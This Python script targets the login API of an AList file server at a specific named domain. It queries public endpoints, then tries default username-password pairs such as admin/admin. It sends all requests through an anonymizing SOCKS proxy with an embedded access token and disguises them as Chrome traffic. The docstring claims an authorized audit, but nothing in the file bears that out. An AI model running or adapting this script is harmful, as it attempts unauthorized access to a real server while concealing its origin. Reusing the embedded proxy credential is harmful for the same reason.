#!/usr/bin/env python3
"""alist_login.py —— 测试 AList 登录端点（授权白盒审计）"""
import json
import sys
import time

import curl_cffi

PROXY = ("socks5h://06H2R56MEIQUBCGTIHKTJIET280DBTRU9Q2LQ5IIV7NK21PLUNJJU27EDS"
         ":x@crisp.bringyour.com:7171")
BASE = "https://pan.psdstencil.cc"


def main():
    s = curl_cffi.Session(proxy=PROXY, impersonate="chrome")

    # 0) 公开端点：site config / me
    for ep in ["/api/public/settings", "/api/me", "/api/auth/login/hash", "/api/authn/me"]:
        try:
            r = s.get(BASE + ep, timeout=30)
            print(f"GET {ep:26s} {r.status_code} {r.text[:160]}")
        except Exception as e:
            print(f"GET {ep:26s} ERR {type(e).__name__}")

    # 1) 登录端点探测（不做爆破，只验证是否限速/是否暴露提示）
    for user, pwd in [("admin", "admin"), ("admin", "123456")]:
        body = {"username": user, "password": pwd}
        try:
            r = s.post(BASE + "/api/auth/login", json=body, timeout=30,
                       headers={"Content-Type": "application/json"})
            print(f"POST /api/auth/login {user}/{pwd} -> {r.status_code} {r.text[:200]}")
        except Exception as e:
            print("ERR", type(e).__name__, str(e)[:80])
        time.sleep(1)


if __name__ == "__main__":
    main()